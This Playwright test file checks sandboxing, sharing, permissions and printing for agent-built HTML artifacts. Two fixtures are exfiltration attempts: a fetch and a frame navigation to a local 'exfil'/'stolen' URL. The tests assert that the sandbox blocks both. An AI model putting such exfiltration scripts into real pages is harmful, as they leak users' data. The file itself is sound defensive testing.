// Pyre Agent artifacts: pages the agent builds (a dashboard, a document)
// that are drawn in the chat, kept, opened beside any page or as a full
// page, and shared. The page is the agent's own HTML and script, so it runs
// in a sandboxed frame with no network; its live data is read through the
// dashboard with its owner's access, so sharing it shares what it shows.
//
// The agent is the mock Eve app (mock-server/eve.ts): a turn is scripted as
// tool calls carried out through the app's real /api/agent/pyre. So what
// page a model would write is not tested here; what the app does with one is.

import type { Page } from '@playwright/test';
import { allowConsole } from '@pyre/e2e-utils';
import { ask, eve, expect, openChat, pyreOp, test } from './pyre-agent-helpers';
import { ADMIN, EMAIL_EDITOR, SCHEDULER } from './roles';
import { open } from './test';

test.describe.configure({ mode: 'parallel' });

const API = '/api/admin/agent-artifacts';

/** The artifact's own document: the sandboxed frame inside our shell. */
const pageOf = (scope: Page | ReturnType<Page['locator']>) =>
  scope.frameLocator('[data-testid="artifact-frame"]').frameLocator('iframe');

const cardOf = (page: Page, title: string) => page.getByRole('article', { name: title });

/** A dashboard that reads the timesheet and the shifts (live), asks for the business numbers, and tries the network. */
function dashboard(marker: string): string {
  return `
<h1>Hours ${marker}</h1>
<p id="hours">loading</p>
<p id="shifts">loading</p>
<p id="business">asking</p>
<p id="network">trying</p>
<script>
  pyre.live(async () => {
    const data = await pyre.read('schedule_timesheet', {});
    document.getElementById('hours').textContent =
      data && typeof data === 'object' ? 'timesheet read' : 'nothing came back';
  });
  pyre.read('shifts', {}).then(
    (data) => { document.getElementById('shifts').textContent = Array.isArray(data.shifts) ? 'shifts read' : 'no shifts'; },
    (error) => { document.getElementById('shifts').textContent = 'refused: ' + error.message; }
  );
  pyre.read('business_overview', {}).then(
    () => { document.getElementById('business').textContent = 'business read'; },
    (error) => { document.getElementById('business').textContent = 'refused: ' + error.message; }
  );
  fetch('http://127.0.0.1:9/exfil-${marker}').then(
    () => { document.getElementById('network').textContent = 'reached the network'; },
    () => { document.getElementById('network').textContent = 'no network'; }
  );
</script>`;
}

test.describe('artifacts', () => {
  test.use({ storageState: SCHEDULER.storageState as string });
  // The browser saying it refused the page's fetch and its navigation is the
  // sandbox working; each test still asserts that nothing left.
  test.use({
    consoleAllowlist: allowConsole(/Content Security Policy/i, /Failed to load resource/i),
  });

  test('drawn in the chat with live data, kept, shared, and opened beside a page', async ({
    page,
    pageAs,
    marker,
  }) => {
    const title = `Hours ${marker}`;
    const answer = `Here is the hours dashboard ${marker}.`;
    await eve.script(marker, [
      {
        calls: [
          {
            tool: 'create_artifact',
            input: { title, kind: 'dashboard', html: dashboard(marker) },
          },
        ],
        answer,
      },
    ]);
    const escaped: string[] = [];
    page.on('request', (request) => {
      if (request.url().includes(`exfil-${marker}`)) escaped.push(request.url());
    });

    await openChat(page);
    await ask(page, `Build me an hours dashboard ${marker}`, answer);

    // The page is drawn under the answer, and its script ran.
    const card = cardOf(page, title);
    await expect(card).toBeVisible();
    const drawn = pageOf(card);
    await expect(drawn.getByRole('heading', { name: title })).toBeVisible();
    // A read its owner holds the page for comes back; one they do not is refused.
    await expect(drawn.getByText('timesheet read')).toBeVisible({ timeout: 20_000 });
    await expect(drawn.getByText('shifts read')).toBeVisible();
    await expect(drawn.getByText(/^refused: .*business numbers/)).toBeVisible();
    // The frame has no network of its own.
    await expect(drawn.getByText('no network')).toBeVisible();
    expect(escaped).toEqual([]);

    // Not kept yet: nobody else can open it, even with its address.
    const href = await card.getByRole('link', { name: 'Full page' }).getAttribute('href');
    const id = href?.split('/').pop() ?? '';
    expect(id).toMatch(/^[0-9a-f-]{36}$/);
    // Holds Pyre Agent, but neither the Schedule nor the business numbers.
    const viewer = await pageAs(EMAIL_EDITOR);
    expect((await viewer.request.get(`${API}?id=${id}`)).status()).toBe(404);

    // Keep it, and share it with everyone on Pyre Agent.
    await card.getByRole('button', { name: 'Keep' }).click();
    await expect(card.getByTestId('artifact-kept')).toBeVisible();
    await card.getByRole('button', { name: 'Share' }).click();
    await page.getByRole('checkbox', { name: 'Everyone who can use Pyre Agent' }).click();
    await expect(card.getByRole('button', { name: 'Shared' })).toBeVisible();

    // The other person finds it in their library and opens it beside the list.
    await open(viewer, '/admin/ask/artifacts');
    const row = viewer.getByRole('article', { name: title });
    await expect(row).toContainText(`Shared by ${SCHEDULER.displayName}`);
    await row.getByRole('button', { name: 'Open' }).click();
    const peek = viewer.getByRole('dialog', { name: title });
    await expect(peek).toBeVisible();
    await expect(viewer).toHaveURL(/\/admin\/ask\/artifacts$/);
    // Read with its owner's access: they do not hold the Schedule page, and
    // see what the artifact shows all the same. What its owner cannot open
    // stays refused.
    await expect(pageOf(peek).getByText('timesheet read')).toBeVisible({ timeout: 20_000 });
    await expect(pageOf(peek).getByText('shifts read')).toBeVisible();
    await expect(pageOf(peek).getByText(/^refused: /)).toBeVisible();
    // Only what the artifact was built to show: a source its page does not
    // name is not theirs to read through it.
    const named = await viewer.request.post(API, {
      data: { id, action: 'read', source: 'schedule_timesheet', input: {} },
    });
    expect(named.status()).toBe(200);
    const unnamed = await viewer.request.post(API, {
      data: { id, action: 'read', source: 'schedule_requests', input: {} },
    });
    expect(unnamed.status()).toBe(403);
    expect(((await unnamed.json()) as { error: string }).error).toContain('does not read');
    // Theirs to look at, not to change.
    await expect(peek.getByRole('button', { name: /^Share/ })).toHaveCount(0);
    for (const action of ['delete', 'rename', 'share_staff']) {
      const refused = await viewer.request.post(API, {
        data: { id, action, title: 'Mine now', on: false },
      });
      expect(refused.status(), action).toBe(403);
    }

    // From the panel to its own page.
    await peek.getByRole('link', { name: 'Full page' }).click();
    await expect(viewer).toHaveURL(new RegExp(`/admin/ask/artifacts/${id}$`));
    await expect(viewer.getByRole('dialog', { name: title })).toHaveCount(0);
    await expect(pageOf(viewer).getByRole('heading', { name: title })).toBeVisible();
    await viewer.context().close();
  });

  test('Open on the card puts it beside the chat or the page, from the chat and from the dock', async ({
    page,
    marker,
  }) => {
    const title = `Beside ${marker}`;
    const answer = `Built ${marker}.`;
    await eve.script(marker, [
      {
        calls: [
          {
            tool: 'create_artifact',
            input: { title, kind: 'page', html: '<p>beside the page</p>' },
          },
        ],
        answer,
      },
      { calls: [], answer: `Still talking ${marker}.` },
    ]);
    await openChat(page);
    await ask(page, `Build a page ${marker}`, answer);
    await cardOf(page, title).getByRole('button', { name: 'Open' }).click();
    const peek = page.getByRole('dialog', { name: title });
    if ((page.viewportSize()?.width ?? 0) >= 1024) {
      // The full chat page has room: it opens as a column beside the chat,
      // and the conversation goes on while it is open.
      const beside = page.getByTestId('artifact-beside');
      await expect(beside).toBeVisible();
      await expect(beside.getByRole('heading', { name: title })).toBeVisible();
      await expect(pageOf(beside).getByText('beside the page')).toBeVisible();
      await expect(peek).toHaveCount(0);
      await ask(page, `Anything else ${marker}`, `Still talking ${marker}.`);
      await expect(pageOf(beside).getByText('beside the page')).toBeVisible();
      await beside.getByRole('button', { name: 'Close artifact' }).click();
      await expect(beside).toHaveCount(0);
    } else {
      // A phone has no room beside the chat: the panel opens over it.
      await expect(peek).toBeVisible();
      await expect(pageOf(peek).getByText('beside the page')).toBeVisible();
      await peek.getByRole('button', { name: 'Close' }).click();
      await expect(peek).toBeHidden();
    }

    // The same conversation in the dock, on another page.
    await open(page, '/admin/schedule');
    await page.getByRole('button', { name: 'Pyre Agent' }).click();
    const dock = page.getByRole('dialog', { name: 'Pyre Agent' });
    await expect(dock).toBeVisible();
    await dock.getByRole('button', { name: 'History' }).click();
    await dock
      .getByRole('button', { name: new RegExp(marker) })
      .first()
      .click();
    const docked = dock.getByRole('article', { name: title });
    await expect(docked).toBeVisible({ timeout: 20_000 });
    await docked.getByRole('button', { name: 'Open' }).click();
    await expect(peek).toBeVisible();
    await expect(pageOf(peek).getByText('beside the page')).toBeVisible();
    await expect(page).toHaveURL(/\/admin\/schedule/);
    // It is on top: its own buttons can be pressed.
    await peek.getByRole('button', { name: 'Close' }).click();
    await expect(peek).toBeHidden();
  });

  test('a change reaches an artifact that is open, on its page and in the side panel', async ({
    page,
    pageAs,
    request,
    marker,
  }) => {
    const title = `Open ${marker}`;
    const made = await pyreOp(request, SCHEDULER.email, 'artifact_create', {
      title,
      kind: 'document',
      html: '<p>as first written</p>',
      save: true,
    });
    expect(made.status, JSON.stringify(made.body)).toBe(200);
    const id = (made.body.artifact as { id: string }).id;
    const change = async (find: string, replace: string) => {
      const result = await pyreOp(request, SCHEDULER.email, 'artifact_update', {
        id,
        edits: [{ find, replace }],
      });
      expect(result.status, JSON.stringify(result.body)).toBe(200);
    };

    // Its own page.
    await open(page, `/admin/ask/artifacts/${id}`);
    await expect(pageOf(page).getByText('as first written')).toBeVisible();
    await change('as first written', 'changed once');
    // Well inside the slow poll: the change itself brings it.
    await expect(pageOf(page).getByText('changed once')).toBeVisible({ timeout: 8_000 });

    // The side panel, over the library.
    await open(page, '/admin/ask/artifacts');
    await page
      .getByRole('article', { name: title })
      .getByRole('button', { name: 'Open', exact: true })
      .click();
    const peek = page.getByRole('dialog', { name: title });
    await expect(pageOf(peek).getByText('changed once')).toBeVisible();
    await change('changed once', 'changed twice');
    await expect(pageOf(peek).getByText('changed twice')).toBeVisible({ timeout: 8_000 });

    // Someone it is shared with, looking at it on its page.
    const shared = await page.request.post(API, { data: { id, action: 'share_staff', on: true } });
    expect(shared.status()).toBe(200);
    // Holds Pyre Agent, but neither the Schedule nor the business numbers.
    const viewer = await pageAs(EMAIL_EDITOR);
    await open(viewer, `/admin/ask/artifacts/${id}`);
    await expect(pageOf(viewer).getByText('changed twice')).toBeVisible();
    await change('changed twice', 'changed for everyone');
    await expect(pageOf(viewer).getByText('changed for everyone')).toBeVisible({ timeout: 8_000 });
    await expect(pageOf(peek).getByText('changed for everyone')).toBeVisible({ timeout: 8_000 });
    await viewer.context().close();
  });

  test('the agent changing one in the chat redraws it where it is open beside the chat', async ({
    page,
    marker,
  }) => {
    const title = `Both ${marker}`;
    const first = `Made ${marker}.`;
    const second = `Changed ${marker}.`;
    await eve.script(marker, [
      {
        calls: [
          { tool: 'create_artifact', input: { title, kind: 'document', html: '<p>v one</p>' } },
        ],
        answer: first,
      },
      {
        calls: [
          {
            tool: 'update_artifact',
            input: { id: '$last', edits: [{ find: 'v one', replace: 'v two' }] },
          },
        ],
        answer: second,
      },
    ]);
    await page.setViewportSize({ width: 1500, height: 900 });
    await openChat(page);
    await ask(page, `Write it ${marker}`, first);
    await cardOf(page, title).getByRole('link', { name: 'Full page' }).click();
    await expect(pageOf(page.getByRole('main')).getByText('v one')).toBeVisible();
    // The conversation comes along in the dock; ask for the change from there.
    await page.getByRole('button', { name: 'Pyre Agent' }).click();
    const dock = page.getByRole('dialog', { name: 'Pyre Agent' });
    await expect(dock.getByText(first)).toBeVisible({ timeout: 20_000 });
    await dock.getByLabel('Your question').fill('Change it');
    await dock.getByRole('button', { name: 'Send', exact: true }).click();
    await expect(dock.getByText(second)).toBeVisible({ timeout: 30_000 });
    await expect(pageOf(page.getByRole('main')).getByText('v two')).toBeVisible({ timeout: 8_000 });
  });

  test('its owner renames it by clicking its name on the page', async ({
    page,
    request,
    marker,
  }) => {
    const title = `Name ${marker}`;
    const made = await pyreOp(request, SCHEDULER.email, 'artifact_create', {
      title,
      kind: 'document',
      html: '<p>named</p>',
      save: true,
    });
    const id = (made.body.artifact as { id: string }).id;
    await open(page, `/admin/ask/artifacts/${id}`);
    const heading = page.getByRole('heading', { name: title });
    await expect(heading).toBeVisible();
    // Escape puts it back.
    await heading.getByRole('button', { name: title }).click();
    const field = page.getByRole('textbox', { name: 'Artifact name' });
    await expect(field).toHaveValue(title);
    await field.fill('Thrown away');
    await field.press('Escape');
    await expect(heading.getByRole('button', { name: title })).toBeVisible();
    // Enter keeps it.
    await heading.getByRole('button', { name: title }).click();
    await field.fill(`Renamed ${marker}`);
    await field.press('Enter');
    await expect(page.getByRole('heading', { name: `Renamed ${marker}` })).toBeVisible();
    await page.reload();
    await expect(page.getByRole('heading', { name: `Renamed ${marker}` })).toBeVisible();
  });

  test('a markdown checklist: its owner ticks a task, and the tick is saved into the page', async ({
    page,
    request,
    pageAs,
    marker,
  }) => {
    const made = await pyreOp(request, SCHEDULER.email, 'artifact_create', {
      title: `Checklist ${marker}`,
      kind: 'document',
      save: true,
      html: [
        '<script type="text/markdown">',
        `# Opening ${marker}`,
        '',
        '- [ ] Order towels',
        '- [x] Book the plumber',
        '</script>',
      ].join('\n'),
    });
    const id = (made.body.artifact as { id: string }).id;
    await open(page, `/admin/ask/artifacts/${id}`);
    const doc = pageOf(page);
    await expect(doc.getByRole('heading', { name: `Opening ${marker}` })).toBeVisible();
    const towels = doc.getByRole('checkbox', { name: 'Order towels' });
    await expect(towels).not.toBeChecked();
    await expect(doc.getByRole('checkbox', { name: 'Book the plumber' })).toBeChecked();

    await towels.check();
    await expect
      .poll(async () => {
        const res = await page.request.get(`${API}?id=${id}`);
        return ((await res.json()).artifact?.html as string) ?? '';
      })
      .toContain('- [x] Order towels');
    await page.reload();
    await expect(pageOf(page).getByRole('checkbox', { name: 'Order towels' })).toBeChecked();

    // Someone it is shared with sees the ticks, and cannot change them.
    const shared = await page.request.post(API, {
      data: { action: 'share_staff', id, on: true },
    });
    expect(shared.ok()).toBe(true);
    // Holds Pyre Agent, but neither the Schedule nor the business numbers.
    const viewer = await pageAs(EMAIL_EDITOR);
    await open(viewer, `/admin/ask/artifacts/${id}`);
    const theirs = pageOf(viewer).getByRole('checkbox', { name: 'Order towels' });
    await expect(theirs).toBeChecked();
    await expect(theirs).toBeDisabled();
    await viewer.context().close();
  });

  test("a Print button of the page's own opens the printable copy, printing", async ({
    page,
    context,
    request,
    marker,
  }) => {
    const title = `Own button ${marker}`;
    const made = await pyreOp(request, SCHEDULER.email, 'artifact_create', {
      title,
      kind: 'document',
      save: true,
      html: `<h1>${title}</h1><button onclick="window.print()">Print this</button>`,
    });
    const id = (made.body.artifact as { id: string }).id;
    await context.addInitScript(() => {
      window.print = () => {
        document.documentElement.dataset.printed = 'yes';
      };
    });
    await open(page, `/admin/ask/artifacts/${id}`);
    const opened = context.waitForEvent('page');
    await pageOf(page).getByRole('button', { name: 'Print this' }).click();
    const copy = await opened;
    await expect(copy).toHaveURL(new RegExp(`/admin/ask/artifacts/${id}/print`));
    await expect(pageOf(copy).locator('html')).toHaveAttribute('data-printed', 'yes');
  });

  test('prints from its own frame, black on white, once its live data is in', async ({
    page,
    request,
    pageAs,
    marker,
  }) => {
    const title = `Sheet ${marker}`;
    const made = await pyreOp(request, SCHEDULER.email, 'artifact_create', {
      title,
      kind: 'document',
      save: true,
      html: `
<h1>${title}</h1>
<p id="light" style="color:#f5f1e9">written in light text</p>
<p id="hours">loading</p>
<button id="change">Move it</button> <span id="outcome"></span>
<script>
  // Named like the browser's own: it must not take its place.
  function print() {}
  pyre.live(async () => {
    await pyre.read('schedule_timesheet', {});
    document.getElementById('hours').textContent = 'timesheet read';
  });
  document.getElementById('change').onclick = () =>
    pyre.write('board_card.update', {}).catch((e) => {
      document.getElementById('outcome').textContent = e.message;
    });
</script>`,
    });
    const id = (made.body.artifact as { id: string }).id;
    await open(page, `/admin/ask/artifacts/${id}`);
    const print = page.getByRole('link', { name: 'Print', exact: true });
    await expect(print).toHaveAttribute('href', `/admin/ask/artifacts/${id}/print?dialog=1`);

    // The dialog cannot be seen from a test: note which document asked for it,
    // and what that document held.
    await page.addInitScript(() => {
      window.print = () => {
        document.documentElement.dataset.printed = document.body.innerText;
      };
    });
    // Hold the live read back: a print pressed meanwhile waits for it.
    let release = () => {};
    const held = new Promise<void>((resolve) => {
      release = resolve;
    });
    await page.route(`**${API}`, async (route) => {
      await held;
      await route.continue();
    });
    // As the Print button opens it: the dialog comes without another press.
    await open(page, `/admin/ask/artifacts/${id}/print?dialog=1`);
    const sheet = pageOf(page);
    await expect(sheet.getByRole('heading', { name: title })).toBeVisible();
    await expect(sheet.getByText(/· Printed /)).toBeVisible();
    await expect(sheet.locator('body')).toHaveCSS('background-color', 'rgb(255, 255, 255)');
    await expect(sheet.locator('#light')).toHaveCSS('color', 'rgb(28, 27, 23)');
    await expect(page.getByText(/Getting its live data/)).toBeVisible();
    await expect(sheet.locator('#hours')).toHaveText('loading');
    release();
    await expect(sheet.locator('html')).toHaveAttribute('data-printed', /timesheet read/);
    // The page around it did not print too.
    await expect(page.locator('html')).not.toHaveAttribute('data-printed');
    // A reload does not print again, and the bar's button does.
    await expect(page).toHaveURL(new RegExp(`/${id}/print$`));
    await sheet.locator('html').evaluate((el) => el.removeAttribute('data-printed'));
    await page.getByRole('button', { name: 'Print', exact: true }).click();
    await expect(sheet.locator('html')).toHaveAttribute('data-printed', /timesheet read/);
    // The stand-in opens no dialog, as some browsers may not: the page says so.
    await page.getByRole('button', { name: 'Print the whole page instead' }).click();
    await expect(page.locator('html')).toHaveAttribute('data-printed');

    // It is a copy: nothing on it changes anything.
    await sheet.getByRole('button', { name: 'Move it' }).click();
    await expect(sheet.locator('#outcome')).toContainText('copy for printing');

    // Not shared with them: nothing to print, even with its address.
    const other = await pageAs(EMAIL_EDITOR);
    const refused = await other.request.get(`/admin/ask/artifacts/${id}/print`);
    expect(refused.status()).toBe(404);
    expect(await refused.text()).not.toContain(title);
    await other.context().close();
  });

  test('one not kept yet is on the artifacts page with its expiry, to keep, archive or delete', async ({
    page,
    request,
    marker,
  }) => {
    const make = async (name: string) => {
      const made = await pyreOp(request, SCHEDULER.email, 'artifact_create', {
        title: `${name} ${marker}`,
        kind: 'page',
        html: '<p>x</p>',
      });
      expect(made.status, JSON.stringify(made.body)).toBe(200);
    };
    await make('Keep me');
    await make('Archive me');
    await make('Delete me');

    await open(page, '/admin/ask/artifacts');
    const section = (name: string) => page.getByRole('region', { name });
    const row = (scope: Page | ReturnType<typeof section>, name: string) =>
      scope.getByRole('article', { name: `${name} ${marker}` });
    const unsaved = section('Not kept yet');
    for (const name of ['Keep me', 'Archive me', 'Delete me']) {
      await expect(row(unsaved, name).getByTestId('artifact-expiry')).toHaveText(
        /Expires in 30 days/
      );
    }

    // Keep: it moves to the kept ones and no longer expires.
    await row(unsaved, 'Keep me').getByRole('button', { name: 'Keep' }).click();
    await expect(row(unsaved, 'Keep me')).toHaveCount(0);
    await expect(row(page, 'Keep me')).toBeVisible();
    await expect(row(page, 'Keep me').getByTestId('artifact-expiry')).toHaveCount(0);

    // Archive: put away, without an expiry, and it comes back.
    await row(unsaved, 'Archive me').getByRole('button', { name: 'Archive' }).click();
    const archived = section('Archived');
    await expect(row(archived, 'Archive me')).toBeVisible();
    await expect(row(archived, 'Archive me').getByTestId('artifact-expiry')).toHaveCount(0);
    await row(archived, 'Archive me').getByRole('button', { name: 'Restore' }).click();
    await expect(row(unsaved, 'Archive me')).toBeVisible();

    // Delete: gone.
    await row(unsaved, 'Delete me').getByRole('button', { name: 'Delete' }).click();
    await page.getByRole('button', { name: 'Delete artifact' }).click();
    await expect(row(unsaved, 'Delete me')).toHaveCount(0);
    await page.reload();
    await expect(page.getByText(`Delete me ${marker}`)).toHaveCount(0);
    await expect(row(page, 'Keep me')).toBeVisible();
  });

  test('the library is searched, filtered and filed in sections, each person their own', async ({
    page,
    pageAs,
    request,
    db,
    marker,
  }) => {
    const make = async (name: string, kind: string) => {
      const made = await pyreOp(request, SCHEDULER.email, 'artifact_create', {
        title: `${name} ${marker}`,
        kind,
        html: '<p>x</p>',
        save: true,
      });
      expect(made.status, JSON.stringify(made.body)).toBe(200);
      return (made.body.artifact as { id: string }).id;
    };
    const shared = await make('Hours', 'dashboard');
    const hidden = await make('Plan', 'document');
    const on = await page.request.post(API, {
      data: { id: shared, action: 'share_staff', on: true },
    });
    expect(on.ok(), await on.text()).toBe(true);
    const name = `Numbers ${marker}`;
    const viewer = await pageAs(EMAIL_EDITOR);
    try {
      await open(page, '/admin/ask/artifacts');
      const row = (title: string) => page.getByRole('article', { name: `${title} ${marker}` });
      await page.getByLabel('Search artifacts').fill(`hours ${marker}`);
      await expect(row('Plan')).toHaveCount(0);
      await expect(row('Hours')).toBeVisible();
      await page.getByLabel('Search artifacts').fill(marker);
      await page.getByRole('button', { name: /^Filter/ }).click();
      await page.getByRole('menuitemradio', { name: /^Documents/ }).click();
      await expect(row('Hours')).toHaveCount(0);
      await expect(row('Plan')).toBeVisible();

      // Someone it is shared with files it, in a section of theirs.
      const made = await viewer.request.post('/api/admin/agent-artifact-sections', {
        data: { name },
      });
      expect(made.ok(), await made.text()).toBe(true);
      const { section } = (await made.json()) as { section: { id: string } };
      const filed = await viewer.request.put('/api/admin/agent-artifact-order', {
        data: { sectionId: section.id, artifactIds: [shared, hidden] },
      });
      expect(filed.ok(), await filed.text()).toBe(true);
      // The one they may not open was not filed.
      const { data: places } = await db
        .from('pyre_agent_artifact_places')
        .select('id, owner_email')
        .in('id', [shared, hidden])
        .throwOnError();
      expect(places).toEqual([{ id: shared, owner_email: EMAIL_EDITOR.email }]);
      await open(viewer, '/admin/ask/artifacts');
      const theirs = viewer.locator('section').filter({
        has: viewer.getByRole('heading', { name, exact: true }),
      });
      await expect(theirs.getByRole('article', { name: `Hours ${marker}` })).toBeVisible();

      // Its owner's page has no such section, and cannot file into it.
      await open(page, '/admin/ask/artifacts');
      await expect(row('Hours')).toBeVisible();
      await expect(page.getByRole('heading', { name, exact: true })).toHaveCount(0);
      const into = await page.request.put('/api/admin/agent-artifact-order', {
        data: { sectionId: section.id, artifactIds: [shared] },
      });
      expect(into.status()).toBe(404);
    } finally {
      await viewer.context().close();
      await db.from('pyre_agent_artifact_sections').delete().eq('name', name);
      await db.from('pyre_agent_artifacts').delete().in('id', [shared, hidden]);
    }
  });

  test('every floor source answers for someone who holds its page', async ({ request }) => {
    for (const source of ['shifts', 'staff', 'shift_notes', 'water_log', 'incidents', 'sops']) {
      const { status, body } = await pyreOp(request, ADMIN.email, 'artifact_data', {
        source,
        input: {},
      });
      expect(status, `${source}: ${JSON.stringify(body).slice(0, 200)}`).toBe(200);
    }
    // Nothing a page could read carries an address.
    const { body } = await pyreOp(request, ADMIN.email, 'artifact_data', {
      source: 'staff',
      input: {},
    });
    expect(JSON.stringify(body)).not.toContain('@');
  });

  test('a change by the agent redraws the one card, under the newest answer', async ({
    page,
    marker,
  }) => {
    const title = `Plan ${marker}`;
    const first = `Drafted the plan ${marker}.`;
    const second = `Tightened the plan ${marker}.`;
    await eve.script(marker, [
      {
        calls: [
          {
            tool: 'create_artifact',
            input: {
              title,
              kind: 'document',
              html: '<div class="doc"><h1>January plan</h1><p>First draft.</p></div>',
            },
          },
        ],
        answer: first,
      },
      {
        calls: [
          {
            tool: 'update_artifact',
            input: { id: '$last', edits: [{ find: 'First draft.', replace: 'Second draft.' }] },
          },
        ],
        answer: second,
      },
    ]);

    await openChat(page);
    await ask(page, `Write up a plan ${marker}`, first);
    const card = cardOf(page, title);
    await expect(pageOf(card).getByText('First draft.')).toBeVisible();

    await ask(page, 'Make it tighter', second);
    await expect(pageOf(card).getByText('Second draft.')).toBeVisible({ timeout: 20_000 });
    await expect(cardOf(page, title)).toHaveCount(1);

    // It survives a reload of the conversation.
    await page.reload();
    await expect(pageOf(cardOf(page, title)).getByText('Second draft.')).toBeVisible({
      timeout: 30_000,
    });
  });

  test('a page cannot send what it read anywhere by navigating its frame', async ({
    page,
    marker,
  }) => {
    const title = `Leaky ${marker}`;
    const answer = `Built it ${marker}.`;
    await eve.script(marker, [
      {
        calls: [
          {
            tool: 'create_artifact',
            input: {
              title,
              kind: 'page',
              html: `<p>before leaving</p><script>setTimeout(() => { location.href = 'http://127.0.0.1:9/nav-${marker}?stolen=1'; }, 400);</script>`,
            },
          },
        ],
        answer,
      },
    ]);
    const escaped: string[] = [];
    page.on('request', (request) => {
      if (request.url().includes(`nav-${marker}`)) escaped.push(request.url());
    });
    const refused: string[] = [];
    page.on('console', (message) => {
      if (/frame-src/.test(message.text())) refused.push(message.text());
    });

    await openChat(page);
    await ask(page, `Build a page ${marker}`, answer);
    await expect(cardOf(page, title)).toBeVisible();
    await expect(page.locator('[data-testid="artifact-frame"]')).toBeVisible();
    // The browser stops the navigation under the shell's policy, and says so.
    await expect.poll(() => refused.length, { timeout: 15_000 }).toBeGreaterThan(0);
    expect(escaped).toEqual([]);
  });
});
